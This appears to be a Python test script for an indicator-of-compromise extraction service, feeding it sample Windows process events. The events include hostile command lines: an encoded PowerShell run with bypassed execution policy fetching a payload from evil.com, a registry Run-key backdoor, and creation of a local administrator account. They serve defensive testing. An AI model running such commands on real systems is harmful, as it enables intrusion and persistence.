import app.api.ioc
import app.services.ioc_service
import app.schemas.ioc
from app.services.ioc_service import extract_iocs

events = [
    {
        "process_name": "powershell.exe",
        "parent_process": "WINWORD.EXE",
        "event_id": 4688,
        "username": "CORP\\ashwin",
        "command_line": "powershell.exe -ExecutionPolicy Bypass -enc SQBmACgA... http://evil.com/payload.ps1",
        "image": "C:\\Windows\\System32\\powershell.exe",
        "hash_sha256": "0000000000000000000000000000000000000000000000000000000000000001",
        "source_ip": "192.168.1.50",
        "destination_ip": "10.10.10.99",
    },
    {
        "process_name": "reg.exe",
        "command_line": "reg.exe add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Backdoor /t REG_SZ /d malware.exe",
        "image": "C:\\Windows\\System32\\reg.exe",
    },
    {
        "process_name": "cmd.exe",
        "command_line": "cmd.exe /c net user hacker P@ssw0rd /add && net localgroup administrators hacker /add",
        "source_ip": None,
        "destination_ip": None,
    },
]

result = extract_iocs(events)
print(f"Executables   ({len(result.executables)}):   {result.executables}")
print(f"IP Addresses  ({len(result.ip_addresses)}): {result.ip_addresses}")
print(f"Domains       ({len(result.domains)}):  {result.domains}")
print(f"URLs          ({len(result.urls)}):    {result.urls}")
print(f"Hashes        ({len(result.hashes)}):   {result.hashes}")
print(f"Registry Keys ({len(result.registry_keys)}): {result.registry_keys}")
print(f"File Paths    ({len(result.file_paths)}):  {result.file_paths}")
print("\nAll imports and extraction logic OK.")
